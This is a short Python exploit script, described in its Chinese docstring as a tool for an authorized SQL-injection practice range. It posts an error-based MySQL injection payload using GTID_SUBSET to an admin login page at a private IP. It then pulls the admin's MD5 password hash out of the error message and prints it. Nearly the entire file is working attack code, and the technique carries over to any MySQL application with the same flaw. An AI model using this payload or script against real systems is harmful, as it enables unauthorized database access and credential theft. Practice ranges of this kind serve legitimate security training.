#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
云帆科技 SQL 注入靶场 —— 提取 admin 的 MD5 哈希

仅用于已授权的内部安全演练。

用法:
    python3 extract_hash.py [目标地址]

示例:
    python3 extract_hash.py http://192.168.200.161
"""

from __future__ import annotations

import re
import sys
import urllib.parse
import urllib.request

DEFAULT_TARGET = "http://192.168.200.161"

PAYLOAD = (
    "admin' AND GTID_SUBSET(concat(0x7e,"
    "(SELECT password FROM admins WHERE username='admin')),1)-- -"
)


def fetch_hash(target: str) -> str:
    target = target.rstrip("/")
    data = urllib.parse.urlencode({"username": PAYLOAD, "password": "x"}).encode()

    request = urllib.request.Request(
        f"{target}/admin/login.php",
        data=data,
        method="POST",
        headers={
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": "zrxx-sqli-range/1.0",
        },
    )

    with urllib.request.urlopen(request, timeout=15) as response:
        html = response.read().decode("utf-8", "replace")

    # MySQL 的 GTID 报错会截掉收尾的 ~，因此只匹配到 32 位哈希为止
    match = re.search(r"~([0-9a-fA-F]{32})", html)
    if not match:
        raise RuntimeError("未在响应中找到 32 位哈希，页面片段：\n" + html[:800])

    return match.group(1).lower()


def main() -> int:
    target = sys.argv[1] if len(sys.argv) > 1 else DEFAULT_TARGET
    try:
        print(fetch_hash(target))
    except Exception as exc:  # noqa: BLE001 - 命令行工具，直接输出错误
        print(f"[!] {exc}", file=sys.stderr)
        return 1
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
